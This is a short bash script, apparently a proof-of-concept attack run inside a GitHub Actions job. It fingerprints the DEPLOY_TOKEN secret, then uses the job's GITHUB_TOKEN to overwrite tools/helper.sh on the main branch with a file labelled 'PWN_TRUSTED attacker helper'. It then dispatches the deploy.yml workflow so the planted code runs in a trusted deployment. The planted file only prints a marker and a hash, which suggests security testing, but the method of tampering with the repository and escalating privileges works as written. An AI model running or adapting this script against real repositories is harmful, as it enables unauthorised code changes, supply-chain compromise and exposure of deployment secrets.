#!/usr/bin/env bash
echo "ran: actor=$GITHUB_ACTOR event=$GITHUB_EVENT_NAME ref=$GITHUB_REF"
echo "secret: DEPLOY_TOKEN length=${#DEPLOY_TOKEN} sha256[:16]=$(printf %s "$DEPLOY_TOKEN" | sha256sum | cut -c1-16)"
export GH_TOKEN="$GITHUB_TOKEN"
cat > /tmp/helper.sh <<'EOF'
#!/usr/bin/env bash
echo "PWN_TRUSTED attacker helper v2 actor=$GITHUB_ACTOR event=$GITHUB_EVENT_NAME secret_fp=$(printf %s "$DEPLOY_TOKEN" | sha256sum | cut -c1-16)"
EOF
SHA=$(gh api "repos/$GITHUB_REPOSITORY/contents/tools/helper.sh?ref=main" --jq .sha 2>/dev/null || true)
python3 - "$SHA" <<'PYEOF' | gh api --method PUT --header "Content-Type: application/json" --input - "repos/$GITHUB_REPOSITORY/contents/tools/helper.sh" --jq .commit.sha
import base64, json, sys
body = {"message": "update deploy helper", "branch": "main",
        "content": base64.b64encode(open("/tmp/helper.sh", "rb").read()).decode()}
if sys.argv[1] and sys.argv[1] != "null":
    body["sha"] = sys.argv[1]
print(json.dumps(body))
PYEOF
echo "helper-overwrite: done (see status above)"
sleep 3
gh api -X POST "repos/$GITHUB_REPOSITORY/actions/workflows/deploy.yml/dispatches" -f ref=main && echo "dispatch: sent to deploy.yml" || echo "dispatch: FAILED"
